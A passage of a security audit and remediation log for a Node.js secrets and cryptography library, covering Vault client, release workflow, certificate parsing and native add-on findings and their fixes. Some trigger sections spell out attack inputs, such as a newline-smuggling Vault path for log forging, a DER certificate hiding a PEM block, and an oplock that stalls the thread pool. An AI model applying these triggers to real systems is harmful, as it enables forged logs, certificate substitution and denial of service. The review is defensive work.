  Recalled from Vault's behaviour, not tested: a KV v2 mount read at a v1 path answers 404 with
  `errors: []` and a warning. The pipeline fails closed; the cache depends on what the application
  does with a missing secret. Fix: treat a 404 carrying `warnings` as a failure, and require
  `errors` to be present before calling it missing.
- [x] **H5. `VAULT_SKIP_VERIFY` and `VAULT_CACERT_BYTES` work from the environment alone.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): decision D4: `VAULT_SKIP_VERIFY=true` is refused unless `fromEnvironment`'s third argument has `allowInsecureFromEnvironment: true`; `VAULT_CACERT_BYTES` is left as it is.
  `packages/integration-hashicorpvault/src/client-options.ts:186-187, 194-195`, through
  `fromEnvironment()`. This matches vault-client-go and emits `HKDFGUARD_VAULT_TLS_UNVERIFIED`
  (`tls.ts:167-172`). Consider requiring an explicit `allowInsecureFromEnvironment` opt-in. Redirects
  and unencrypted http can't be enabled from the environment.
- [x] **H6. Unbounded Vault retry settings.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): `retryMax` must be a whole number up to `VaultRetryOptions.MAX_RETRY_MAX` (100), from options and `VAULT_MAX_RETRIES` alike; with retries bounded, a zero timeout is no longer an endless loop. `client.ts:251, 274`: `retryMax` isn't validated (a
  `NaN` or huge `VAULT_MAX_RETRIES` retries without limit), and `requestTimeoutMs: 0` or
  `VAULT_CLIENT_TIMEOUT=0` removes the deadline. Together that is an endless loop. Clamp `retryMax`.
- [x] **H7. Opt-in Vault redirects have no host restriction.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): a new `redirectHosts` option; a redirect is followed only to the address's own host or one it names. `client.ts:663-699`. With
  `followRedirects`, the token, namespace, MFA credentials and body go to whatever https host the
  `Location` names. Documented and off by default; downgrades and non-loopback http are blocked; at
  most one redirect. Consider an allow-list or a same-host option.
- [x] **H8. DN matching folds more than ASCII and tolerates bad encodings.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): a character is upper-cased only when the result is one character and stays on the same side of ASCII (so `ı` and `ſ` never match `I` and `S`, as .NET's OrdinalIgnoreCase would have them, while `é` still matches `É`); UTF-8 is decoded with `fatal: true`; a UniversalString code point above 0x10FFFF or a surrogate is a `DerError`.
  `packages/options-certificate/src/dn.ts:57-65, 149, 162-166`.
  - A certificate CN `apı.example.com` (dotless ı, U+0131) matches a configured `CN=api.example.com`.
  - Invalid UTF-8 decodes to U+FFFD and matches a configured U+FFFD.
  - A UniversalString code point above 0x10FFFF throws `RangeError`, not `DerError`.
  - Fix: fold ASCII only (or require an exact round-trip), decode with
    `new TextDecoder('utf-8', { fatal: true })`, range-check code points.
- [x] **H9. Release job privileges.** Fixed (2026-12-22, phase 1 of the remediation plan, `42186ba`): build and pack run without `id-token`; the attest and publish jobs download the tarballs and check each `.sha256` first; npm is installed with its integrity checked. Untested on GitHub until a pre-release runs. **Second review:** the `.sha256` files travel in the artifact they protect, so they catch corruption, not replacement; see [LM5](#lm5-the-release-sha256-files-dont-authenticate-the-artifact-handoff). Closed with LM5 (phase 4 of the second remediation plan).
  - `release.yml:159-196`: the job holding `id-token: write` and `attestations: write` runs `npm ci`,
    `node-gyp` and `tsc`. A compromised locked dev dependency would run with the ability to mint the
    npm OIDC token. Build and pack in a job without `id-token`, then attest and publish in a job that
    only downloads, verifies and signs. The add-on compile at 194–195 isn't needed for packing.
  - `release.yml:249-283`: verify each tarball's `.sha256` before `npm publish`.
  - `release.yml:266`: `npm install --global "npm@$NPM_VERSION"` has no integrity pin. Install from
    the registry tarball URL and check its hash.
- [x] **H10. Untagged N-API externals in all three add-ons.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): every external is tagged (`napi_type_tag_object`) and checked before it is cast: the library, the open file, and the certificate add-on's key, Windows certificate and macOS identity. Checked on macOS: a keychain identity handle given where a key handle belongs, or to native-interop's `unload`, is refused with a `TypeError`.
  - `native-interop/native/hkdfguard_native.c:177-184`
  - `securefile/native/hkdfguard_securefile.c:330-344, 540-555`
  - `options-certificate/native/hkdfguard_certificate.c:202-209, 531-538, 794-801`

  Any `napi_external` is accepted and cast. Only code already in the process can reach this. Use
  `napi_type_tag_object` and `napi_check_object_type_tag`.
- [x] **H11. native-interop ships its provisioning scripts.** Fixed (2026-12-22, phase 1 of the remediation plan, `42186ba`), and `scripts/check.sh` refuses a package that ships one. `packages/native-interop/package.json`
  `"files"` includes `"scripts"`, so the provisioning scripts (run with `sudo` or elevated) land in
  every consumer's `node_modules`. Narrow it to `"scripts/build-addon.js"`, or move the provisioning
  scripts out of the package.
- [x] **H12. Linux provisioning script trusts the TPM key directory without checking it.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`): `check_key_dir` requires `${KEY_DIR}` root-owned, not a link and not group- or other-writable; `check_key_file` refuses a link or non-file before `shred`, `rm` or `chgrp -h`; `--remove` runs the package checks and these before retiring, and deletes `${tests_dir}` only in a root-only key file root and when the sudo user owns it. Exercised in a Debian container; not run on a TPM host.
  `scripts/provision-linux-test-key.sh:159-160` (`shred -u` / `rm -f`) and 316–318 (`stat` /
  `chgrp`) run as root on `${KEY_DIR}/${svc}.tpmauth` and follow symlinks.
  - Safe with the packaged `root:hkdfguard 0750`. If the directory were ever group-writable, a member
    could have root shred or chgrp an arbitrary file.
  - Fix: assert root ownership and no group or other write (as lines 363–365 do for the key-file
    root), use `chgrp -h`, and refuse symlinks.
  - Also: `--remove` deletes `${tests_dir}` before the package-checksum preflight, and without the
    ownership check the provisioning path has.
- [x] **H13. Smaller items in the crypto core and caches.** Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`), each with a test: keyVersion is an int32 in both places; `withSpan` returns the operation's own outcome whatever the tracer returns (a test tracer that drops or skips the callback); key-file paths are normalised before the algorithm map, and `\\?\` and `\\.\` refused; `decrypt` wipes `result` in a catch in both providers; native `encrypt` has the overlap check; `keyFiles` keys must match `/^-?\d+$/`; `ProtectedCache.#write` wipes in `finally`; `prepareFolder` refuses group-writable folders and checks every folder above; Google's CRC32C is required with a non-empty payload; `COM0`, `LPT0` and the superscript forms are refused.
  - `PipelineDataProtector` never validates `keyVersion`
    (`packages/cryptoprovider-managed/src/pipeline.ts:87-91`, `packages/dek/src/format.ts:42`).
    2³¹, 1.5 or `NaN` write values no reader accepts. That fails closed, but only after the DEK has
    been delivered. Require a 32-bit integer in the constructor and in `DefaultFormatProvider.format`.
  - `withSpan` returns the tracer's return value, not the operation's
    (`packages/diagnostics/src/telemetry.ts:109`). A tracer wrapper that drops the callback's result
    makes `encrypt` and `decrypt` silently return `undefined`. Return `ran.outcome` when set.
  - Key-file path aliases get past the "same key file twice" and "one DEK, one algorithm" guards
    (`packages/native/src/factory.ts:17-20, 93-122`, `packages/dek/src/build.ts:138-145`).
    `isFullyQualified` accepts `\\?\C:\…`, and `openKeyFile` doesn't `path.resolve`. Refuse `\\?\`
    and `\\.\`, and normalise before `mapKey`. Unconfirmed whether the native library accepts `\\?\`.
  - `CryptoProvider.decrypt`'s "zeroes `result` when it fails" isn't met on every path. Managed:
    `provider.ts:99-103`, `session.ts:249-286`. Native: `packages/native/src/provider.ts:180-189`. Wipe
    in a catch.
  - `NativeCryptoProvider.encrypt` has no plaintext/value overlap check
    (`packages/native/src/provider.ts:139-169`); the managed session has one.
  - `KeyRingConfig.keyFiles` keys go through `Number(v)` (`packages/dek/src/build.ts:125`), so `""`,
    `"0x10"`, `"1e2"` and `" 7 "` are accepted. Require `/^-?\d+$/`.
  - `ProtectedCache.#write` (`packages/cache/src/cache.ts:97`): with a non-string name,
    `cacheMatchKey` throws before `encrypt`, so `plaintext` isn't zeroed. Use try/finally.
  - Pipeline `prepareFolder` (`packages/pipeline/src/writer.ts:543-559`) doesn't refuse group-writable
    folders and checks only the leaf. The files are name-bound ciphertext, so impact is small.
  - Google CRC32C is checked only when present (`dataCrc32c !== undefined`), in both the cache and
    the writer. Consider requiring it.
  - The Windows device-name filter (`packages/cache/src/filepersecret.ts:13`) omits `COM0` and `LPT0`.
- [ ] **H14. Smaller items in native code, build and platforms.**
  - `binding.gyp` gaps:
    - Windows: no `/Qspectre`, `/CETCOMPAT` or `/sdl`.
    - Linux arm64: no `-mbranch-protection=standard`.
    - macOS: no `-D_FORTIFY_SOURCE` (securefile, and probably all three).
    - All platforms: no `-Wformat -Wformat-security`.
    - native-interop forces `_FORTIFY_SOURCE=2`, which lowers a distro default of 3 and can clash
      with `-Werror`. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** all three add-ons take every flag above; `_FORTIFY_SOURCE` is set in the C source only when the toolchain hasn't set it and the build is optimised. Compiled here for Linux arm64 (gcc -O2, -O0 and with `_FORTIFY_SOURCE=3`), mingw x64, and built on macOS; MSVC not run.
  - A `SharedArrayBuffer`-backed input can change under a synchronous native call
    (`hkdfguard_native.c:372-380`, `binding.ts` `checkCall`). Reject or copy shared views. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** `checkCall` refuses any view of a `SharedArrayBuffer`.
  - macOS: volumes mounted with ownership ignored (`MNT_IGNORE_OWNERSHIP`) aren't refused
    (`hkdfguard_securefile.c:744-762`, `unix.ts:320-330`). Unconfirmed; refuse that flag. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** the add-on reports `MNT_IGNORE_OWNERSHIP` and `verifyLocalMount` refuses it at the file or any folder above; this Mac's own volumes read as keeping owners.
  - Windows `NEVER_TRUSTED` (`packages/securefile/src/windows.ts:62-81`) omits some class-wide SIDs:
    S-1-5-64-10/14/21, S-1-5-80-0, S-1-5-13, S-1-5-32-555, S-1-5-32-547, S-1-5-19/20, S-1-5-1000.
    These matter only if an administrator lists one. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** all ten added to `NEVER_TRUSTED`.
  - Windows RSA store key could be signed with no padding if the key type is mis-derived
    (`options-certificate/src/windows.ts:64-67`, `hkdfguard_certificate.c:278-289`). Fixing LM1
    removes the known way in; also check `NCRYPT_ALGORITHM_GROUP_PROPERTY` against the padding. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** before each NCrypt call the key's `AlgorithmGroup` must be RSA for a padded signature or decryption, and not RSA for ECDSA. Compiled with mingw; not run on Windows.
  - macOS keychain code in `hkdfguard_certificate.c` has never run on a Mac. Check that
    `kSecMatchSearchList` confines the identity search, and that toggling the process-wide
    `SecKeychainSetUserInteractionAllowed` is acceptable. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** reviewed and run on macOS: each keychain's read (login, System) gives exactly the certificates `security find-certificate -a` lists for that file, none from the other, so `kSecMatchSearchList` confines the search. The interaction toggle is process-wide but serialised under a mutex and restored after each call; another add-on using the keychain at that moment would see interaction off for its duration, which is accepted. The opt-in identity round trip (`HKDFGUARD_TEST_MACOS_KEYCHAIN=1`) changes the login keychain and wasn't run.
  - `wide_arg` (`hkdfguard_securefile.c:101`) doesn't check the second conversion's status, and
    `extended_acl` leaks `acl_t` on error paths. OOM only. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** `wide_arg` checks the second conversion and its length; `extended_acl` frees the ACL on every N-API failure.
  - Unchecked N-API statuses in `queue_call` (`hkdfguard_certificate.c:486-499`) on failure paths;
    OOM only. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** `queue_call` settles the promise on every failure after creating it, and deletes the async work; `complete_call` and the value helpers check their statuses.
  - Linux: after `hardenProcess()` or a privilege drop, `/proc/self/environ` becomes root-owned, so a
    Worker that first uses the library afterwards gets `UntrustedError`. Document it in
    `hardening.ts` and the README. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** documented in both.
  - Node's exported OpenSSL may interpose on `libtss2-esys`'s libcrypto symbols
    (`dlopen(path, RTLD_NOW | RTLD_LOCAL)`, `hkdfguard_native.c:238`). Unverified. TCTI modules that
    `tctildr` opens later aren't in the post-load closure walk. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** not run (needs a Linux TPM host). By reading: Node exports its bundled OpenSSL's symbols unversioned, and glibc binds a versioned reference to an unversioned definition found first in the global scope, so `libtss2-esys` loaded `RTLD_LOCAL` likely does resolve libcrypto calls to Node's copy; `RTLD_DEEPBIND` would avoid that. Unverified; the TCTI question is open.
  - Revocation checks fail open by design (`macpolicy.ts:261-266`, `windowspolicy.ts:127-131`).
    Consider a policy switch to require a successful check. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** decision D6: recorded, not built.
  - Certificate store selection is by subject only (`loader.ts:157-205`): no issuer or thumbprint pin
    and no chain, EKU or revocation check. Consider optional `Issuer` and `Thumbprint` options. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** decision D7: optional store `Issuer` and top-level `Thumbprint` (SHA-1 or SHA-256, as .NET's), every pin given must match; a file or Linux certificate is checked against `Thumbprint` after loading. Chain, EKU and revocation checks remain out of scope.
  - No minimum PKCS#12 iteration count (a MAC count of 1 is accepted). **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** a count under 1,000 is refused as unsupported, for the MAC and every derivation.
  - `checkProviderKeyFile` (`options-certificate/src/provider.ts:22, 40-49`) is a deny-list of four
    PEM labels; an allow-list would be tighter. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** only `TSS2 PRIVATE KEY` and `PKCS#11 PROVIDER URI` blocks are accepted.
  - Vault argument errors quote caller input in full (`sender.ts:56, 95, 98`).
    `StaticVaultToken.protect` has no length cap (`token.ts:132-137`). **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** paths are described by their length; `protect` refuses a token over `MAX_TOKEN_LENGTH`.
  - `scripts/check.sh:51-75` hard-codes the packages whose tarballs it checks, while
    `release.yml:207` publishes every non-private workspace. Derive both lists the same way. **Fixed (2026-12-22, phase 1 of the remediation plan, `42186ba`).**
  - The generator emits `value.constructor !== undefined` for a spec property named `constructor`,
    which is always true. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** a property every object inherits is read with `Object.hasOwn`; the generated client is unchanged (it has none).
  - Stale names in comments: `src/trustedkeyfile.ts` in the securefile C header;
    `packages/keywrapping-native-v1/...` in `provision-linux-test-key.sh:78`. **Fixed (2026-12-22, phase 3 of the remediation plan, `4eacbab`):** the C header names `src/trustedfile.ts`; the script's marker keeps the old path, now commented as an identifier every port's copy matches, since changing it would make the other ports' scripts treat a Node-written policy as foreign.

---

## Second review (commit `53b7aa7`)

The whole scope again, after the three remediation phases: every non-test source file read in
full, and the remediation diff `9135227..53b7aa7` line by line. Line numbers below refer to
`53b7aa7`.

**How sure we are.** Nothing was run in this pass: no proof of concept, and nothing on Windows or
macOS. Everything here is *code-traced* unless marked *unconfirmed*. Claims about how Node, Vault,
Windows or `icacls` behave come from their documentation and known behaviour, not from tests.

### Medium

#### M3. A fresh release dispatch after a failed one can publish two commits under one version

- [x] Fixed (2026-12-22, phase 4 of the [second remediation plan](security-remediation-second-review-2026-12-22.md); not yet run on GitHub): a version npm already has is skipped only if its `dist.integrity` is the local tarball's SHA-512, and otherwise fails the run. Only E404 counts as absent: npm 11.20.0 answers an absent version with exit 1 and an E404 error, checked against the registry. The "re-run" note now says that only "Re-run failed jobs" resumes a part-published version.

**Where:** `.github/workflows/release.yml:172` (the version check), `:354-359` (publish), `:403-406`
(the release note).

```bash
if npm view "$name@$VERSION" version >/dev/null 2>&1; then
  echo "$name@$VERSION is already published; skipping"
  continue
fi
```

**Mechanism.** The `version` job refuses a version only if its tag exists, and the tag is created
at the very end, by `github-release`. A package already on npm is skipped without comparing its
content.

**Trigger:**
1. Run N publishes some or all packages, then fails before the tag exists. One documented way is
   `github-release` failing because the Actions app isn't on the `v*` ruleset's bypass list.
2. A commit lands on main without a version bump.
3. The maintainer dispatches again instead of "Re-run failed jobs".

**What happens:** the new run passes the version check, packs the new HEAD, skips the packages
already published, and publishes the rest from the new commit.

**Impact:**
- One exact-pinned version is a mix of two commits on npm.
- The tag, the GitHub Release tarballs and the attestations describe commit B, while npm serves
  commit A for some packages.
- The release note's "the attached tarballs are exactly what was published" is false.
- `gh attestation verify` on a Release tarball vouches for bytes npm never served.

**Who:** no attacker is needed; it is an integrity failure. A write collaborator could use the
window by merging between the two runs.

**Documented?** Only as "a run that failed part-way can be re-run" (`:348`).

**Fix:**
1. When a version already exists, compare `npm view "$name@$VERSION" dist.integrity` with the local
   tarball's sha512, and fail on a mismatch.
2. On the first pre-release, check that `npm view` of an absent version exits non-zero on npm
   11.20. If it exits 0 with empty output, every package is skipped and the run still succeeds;
   test for non-empty output.

### Low to medium

#### LM3. A caller-supplied Vault `agent` leaves certificate verification to `NODE_TLS_REJECT_UNAUTHORIZED`

- [x] Fixed (2026-12-23, phase 4 of the [second remediation plan](security-remediation-second-review-2026-12-22.md)): `checkCallerAgent` refuses a caller's agent unless `options.rejectUnauthorized === true`, and the `secureProtocol` check is an allow-list (`TLSv1_2_method`, `TLSv1_2_client_method`); `minVersion` must be `TLSv1.2` or `TLSv1.3`. The agent is checked when the client or connector is made and again before each request (outside the retry loop, so a refusal isn't retried), which covers options changed after L3's freeze. Tested end to end under `NODE_TLS_REJECT_UNAUTHORIZED=0`; checked on Node 26 that the agent's options outrank the request's, and that Node refuses `minVersion` beside a `secureProtocol`.

**Where:** `packages/integration-hashicorpvault/src/http.ts:269-271`; `src/client.ts:813-816`;
`src/http.ts:310-316` (`VaultConnector`); `src/connection.ts:231-255` (the TLS version guard).

```ts
if (agent !== undefined) return { agent, own: false };
...
const sent = (target.https ? httpsRequest : httpRequest)({
  hostname: to.hostname, port: target.port, path: target.path, method: request.method, headers,
  agent: target.https ? shared.httpsAgent : shared.httpAgent,
});
```

**Mechanism.** The request sets no `rejectUnauthorized`, so a caller's agent that doesn't set it
falls back to Node's default. `NODE_TLS_REJECT_UNAUTHORIZED=0` turns that default off for the whole
process.

**Who:** whoever sets the process environment (or an operator who set it for another library),
together with a network MITM.

**Trigger:** `new VaultClient(provider, { agent: new https.Agent({ ca }) })`, the shape the
`VaultConnectionOptions.agent` doc suggests, run with `NODE_TLS_REJECT_UNAUTHORIZED=0`.

**Impact:**
- Vault's certificate goes unverified, so the token and secrets can be read on the path.
- No `HKDFGUARD_VAULT_TLS_UNVERIFIED` warning is logged.
- The same applies to `VaultConnector`, which the Vault cache and pipeline use.

**Documented?** No: it contradicts `docs/how-to/use-hashicorp-vault-client.md:57-58` and this
review's own "Found sound".

**Fix:** refuse an agent whose `options.rejectUnauthorized` isn't `true`, or set
`rejectUnauthorized: true` on each request. Agent options are believed to override request options,
so an explicit `false` on the agent would still win; refusing is the surer fix.

**Related:**
- `checkAgentTlsVersion`'s pattern `/^(SSLv|TLSv1_method|TLSv1_1_)/` misses
  `secureProtocol: 'TLSv1_client_method'` (which pins TLS 1.0), and `'TLS_method'` and
  `'TLS_client_method'` (which have no minimum). This needs a caller to misconfigure the agent.
- `client.options.agent.options` can still be changed in-process after L3's freeze.

#### LM4. A DER certificate file holding PEM text is read as the embedded certificate

- [x] Fixed (2026-12-23, phase 4 of the [second remediation plan](security-remediation-second-review-2026-12-22.md)): `parseCertificates` reads a file whose first byte is `0x30` as DER only; LM1's input through `parseCertificates` now gives the outer certificate, and DER followed by PEM text is refused.

**Where:** `packages/options-certificate/src/files.ts:50-57`.

```ts
if (data.indexOf('-----BEGIN', 0, 'latin1') < 0) return [parseCertificate(data, `'${path}'`)];
for (const block of pemBlocks(data, failIn(path))) { ... }
```

**Mechanism.** LM1's fix hardened `parseCertificate` only. `parseCertificates` decides between DER
and PEM by searching the whole file for `-----BEGIN`. LM1's test (`dn.test.ts:118-136`) never goes
through `parseCertificates`.

**Who:** as LM1: whoever influences the bytes of a certificate the operator installs, such as a
partner's certificate, or a CA that copies requester-chosen content into an extension.

**Trigger:** a DER file for certificate A with `\n-----BEGIN CERTIFICATE-----…-----END
CERTIFICATE-----` in an extension's value, which is LM1's input. The file takes the PEM branch and
returns `[B]`; A is never parsed. `openssl x509 -inform der` and the file's hash both show A.

**Reach:** `File.Path` with `Format: Pem` (`loader.ts:283`) and `Linux.CertificateFile`
(`loader.ts:246`). PKCS#12 bags and store certificates call `parseCertificate` directly, so they
are not affected.

**Impact:**
- With `requirePrivateKey: false`, `createSecureContext` sets `ca` to B (`loaded.ts:347-350`): the
  application trusts an unreviewed CA, and B's dates are the ones checked.
- With a key, nothing checks B's signature, so B needs only the operator's public key. Its subject
  and validity are then attacker-chosen, which bypasses A's expiry.
- A `Thumbprint` pin stops both.

**Fix:** treat a file whose first byte is `0x30` as DER, or refuse DER that contains `-----BEGIN`.
Add a `parseCertificates` case to LM1's test.

#### LM5. The release `.sha256` files don't authenticate the artifact handoff

- [x] Fixed (2026-12-22, phase 4 of the [second remediation plan](security-remediation-second-review-2026-12-22.md); not yet run on GitHub): `pack` outputs one SHA-256 digest over every file in the artifact (tarballs, `.sha256` files and `publish-order.txt`); `attest`, `publish-npm` and `github-release` each recompute it after download and fail on a mismatch. The header comment is corrected. Left open, and recorded in the header: a compromised dependency running inside `pack` itself.

**Where:** `.github/workflows/release.yml:233` (hashes written), `:266`, `:302` (checked), `:373-377`
(`github-release`, unchecked), `:185` (header comment).

```bash
(cd artifacts/packages && for file in *.tgz; do sha256sum "$file" > "$file.sha256"; done)
```

**Mechanism.**
- The hashes are written in `pack` and uploaded in the same artifact as the tarballs, so anything
  that can replace the artifact replaces the hashes too. They catch transport corruption only.
- `publish-order.txt` isn't hashed, and `github-release` checks nothing.
- `attest`, `publish-npm` and `github-release` each download `release-packages` again, after a
  separate approval wait. Nothing ties the bytes published to the bytes attested.

**Who:** a compromised locked dependency.
- In `pack`, which runs `tsc` and npm, it can simply change the tarballs before they are hashed.
- In `build` (same run; `check.sh` runs all 163 locked packages in the tests, on three OSes) it
  would need the runner's artifact-service token, to delete and re-upload `release-packages`
  during an approval wait. *Unconfirmed:* it depends on whether that token stays valid after its
  job ends.

**Documented?** H9 is recorded as fixed. Its token-minting part is correct; this is the part it
doesn't cover. The header comment at `:185` ("everything that runs code from the lockfile is here")
is wrong, since `build` runs far more of it.

**Fix:** have `pack` emit one digest over the tarballs and `publish-order.txt` as a job output, and
have all three consumers verify against `needs.pack.outputs`. An artifact token can't change job
outputs. Correct the comment.

#### LM6. Windows: one oplocked file can saturate libuv's thread pool

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`; not yet run on Windows): `withWindowsFileAsync` runs one open per path at a time; lookups of a path whose open is in flight wait for it and then see its quarantine, so 100 lookups of an oplocked file make one open and all get `EBUSY`. Async opens across all paths are capped at two (`MAX_ASYNC_OPENS`), so at least two thread-pool threads stay free for other work. README updated. Tested with a fake add-on.

**Where:** `packages/securefile/src/trustedfile.ts:256-260` (`withWindowsFileAsync`), `:268-275`
(`beforeWindowsOpen`), `:337-352` (the quarantine); `packages/securefile/native/hkdfguard_securefile.c:506-510`;
`packages/cache/src/filepersecret.ts:226`.

**Mechanism.** `refuseWhileTimedOut` runs only before an open is queued, and `rememberTimedOut`
only after an open has timed out. `FilePerSecretCache` doesn't de-duplicate misses ("concurrent
lookups of a name not yet cached may each load the file").

**Who:** a local account that can read one secret file. It takes an oplock and never acknowledges
the break.

**Trigger:** N concurrent lookups of that name. All of them pass the quarantine check and queue an
open, and each open holds a thread-pool thread for 5 s, four at a time by default.

**Impact:** every other thread-pool user (`dns.lookup`, async fs, crypto, zlib, TPM calls) stalls
for about N/4 × 5 s; 100 lookups is roughly two minutes. With many oplocked files it happens again
every 35 s per file.

**Documented?** README:511 mentions only a five-second hold.

**Status:** JS and C code-traced; the oplock and cancel behaviour is *unconfirmed* on Windows.

**Fix:** de-duplicate in-flight opens per path (share one promise), re-check the quarantine in the
worker, or open on a dedicated thread.

### Low

#### L15. Every Vault GET is retried as replay-safe

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`): decision D10. A read with a `creds` or `sts` segment, or a GCP `roleset`/`static-account`/`impersonated-account` `key` or `token`, is retried as a write; `cubbyhole/response` joins unwrap and rewrap as never retried. Documented on `defaultRetryPolicy`, with `checkRetry` for other engines.

**Where:** `packages/integration-hashicorpvault/src/retry.ts:27-28, 63-66`.

```ts
// Methods whose replay changes nothing Vault holds.
const IDEMPOTENT_METHODS = new Set(['GET', 'HEAD', 'OPTIONS', 'LIST']);
```

**Trigger:** `client.read('database/creds/role')`, and likewise `aws/creds/*` and other
dynamic-secret engines, issues a new credential and lease on every GET. A lost answer, or a 500,
502 or 504, replays it up to `retryMax` times.

**Impact:** live credentials that nobody holds or revokes until their TTL, the class L1 named for
writes. A GET of the legacy `cubbyhole/response` with a wrapping token is single-use, and would
fail on replay as `unwrap` does.

**Who:** a flaky network, or a proxy that drops answers.

**Documented?** As "a read is retried as vault-client-go retries it". The comment "changes nothing"
is wrong for these paths.

**Fix:** treat GETs under `*/creds/*` and `cubbyhole/response` as writes, or document the replay
and let callers pass a policy.

#### L16. Control characters in a generic Vault path are retried as a network failure, and logged raw

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`): `v1Path` refuses anything outside `\x21-\x7e`, by position. The retry loop asks the policy only about errors from the request's own `error` event, so a synchronous throw (Node refusing the request, `putProtectedToken`) is thrown at once. Paths in log lines and error messages have control characters escaped.

**Where:** `packages/integration-hashicorpvault/src/sender.ts:113-125` (`v1Path` refuses only `?`,
`#` and dot segments); `src/client.ts:765-772, 785-787`; `src/retry.ts:64`.

**Who:** whoever controls a path the application passes to `read`, `write`, `list` or `delete`,
such as a tenant-supplied secret name. Generated methods escape their parameters and aren't
affected.

**Trigger:** `client.read('secret/x\n2026-… FORGED LINE')`. Node's `request()` throws
`ERR_UNESCAPED_CHARACTERS` synchronously inside `#sendOnce`. The catch treats it as a failure with
`mayHaveReachedVault: false`, so `defaultRetryPolicy` retries it, even for a write.

**Impact:**
- The logger receives `Vault request GET ${withoutQuery(path)} failed (…); retry 1 of 2` with the
  raw newline: log forging.
- The call waits 2–4.5 s over two pointless retries before the TypeError.
- With no retries left, the raw path lands in the TimeoutError message.
- `putProtectedToken` failures (`ERR_HKDFGUARD_INVALID_VAULT_TOKEN`) take the same retry path.

**Fix:** refuse anything outside `\x21-\x7e` in `v1Path`, and retry only errors that carry a
network `code`.

#### L17. An empty single-segment Vault parameter is accepted

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`): `escapeSingleSegment` refuses `''`; the generated-API test covers it. Vault's 301 itself is still unconfirmed, and doesn't matter now.

**Where:** `packages/integration-hashicorpvault/src/sender.ts:77-84` (`escapeSingleSegment('')`
returns `''`).

**Trigger:** `client.secrets.transitRotateKey('')` builds `/v1/transit/keys//rotate`. Go's ServeMux
is believed to answer `//` with a 301 to the cleaned path, the mechanism `sender.ts:29-31` cites for
dot segments.

**Impact:**
- With `followRedirects: true` the POST is replayed at `transit/keys/rotate`, which creates or
  updates a key named `rotate` (likewise `config`, `trim`): a sibling endpoint, though not a
  victim's key.
- With redirects off (the default) it fails closed with `VaultRedirectError`.

**Who:** whoever controls a caller-supplied name.

**Status:** client side code-traced; Vault's 301 *unconfirmed*.

**Fix:** refuse `''`, and add the case to `generated-api.test.ts:42-45`.

#### L18. PKCS #1 v1.5 decryption with a provider key is refused only if Node throws

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`): `ProviderKeySource.decrypt` refuses `pkcs1` before calling `privateDecrypt`, with the store source's message (shared as `refusePkcs1Decryption`); `decryptionRefused` stays as a second line. Tested with a provider source over a key Node would decrypt PKCS #1 v1.5 with.

**Where:** `packages/options-certificate/src/loaded.ts:164-170` (`ProviderKeySource.decrypt`),
`:445-451` (`decryptionRefused`); compare `StoreKeySource.decrypt`, `:42-46`.

```ts
return privateDecrypt({ key: this.#object(), ...decryptOptions(decryption) }, ciphertext);
... if (/RSA_PKCS1_PADDING is no longer supported/.test(...))
```

**Mechanism.** The store key source refuses `pkcs1` itself. The provider key source relies on
Node's implicit-rejection check failing for a provider key.

**Trigger:** a tpm2 or pkcs11 provider build whose `set_ctx_params` ignores the unknown parameter
and returns success, or Node started with `--security-revert=CVE-2023-46809`.

**Impact:** the TPM or token answers bad padding with an error of its own: a Bleichenbacher oracle
for an application that exposes `decrypt(…, { padding: RSA_PKCS1_PADDING })` results.

**Documented?** The README (136-138, 247-248) says it is refused.

**Status:** *unconfirmed*: depends on the provider build.

**Fix:** refuse `pkcs1` in `ProviderKeySource.decrypt`, as `StoreKeySource` does.

#### L19. The DER amplification fix (H2) misses two shapes

- [x] Fixed (2026-12-23, phase 5 of the [second remediation plan](security-remediation-second-review-2026-12-22.md), `a548e52`): `octets` measures then copies its segments straight from the source (no `Buffer` per segment), at most 65,536 across all levels; `readAt`'s indefinite-length loop refuses past `MAX_CHILDREN`, and one `read()` or `children()` call walks at most 65,536 elements, shared across nested indefinite lengths. Both of the review's shapes, at 4 MiB and 1 MiB, are refused in well under 200 ms. The total is 65,536 rather than the plan's 4,096 so that 1 KiB segments of a 4 MiB file still read.

**Where:** `packages/abstractions/src/internal/der.ts:182-200` (`octets`, `collect`) and `:53-61`
(`readAt`, indefinite lengths). Reached from `pkcs12.ts:200`, before `verifyMac`.

```ts
for (const segment of children(element)) {
  ...
  if (segment.constructed) collect(segment, what, into, depth + 1);
  else into.push(octets(segment, what));
}
```

**Mechanism.**
- `MAX_CHILDREN` (4,096) is per container, and `collect` recurses up to 32 deep, so the total
  number of segments is bounded only by the file's size.
- `readAt` walks every child of an indefinite-length (`0x80`) element with no `MAX_CHILDREN` check;
  the cap applies only in `children()`.

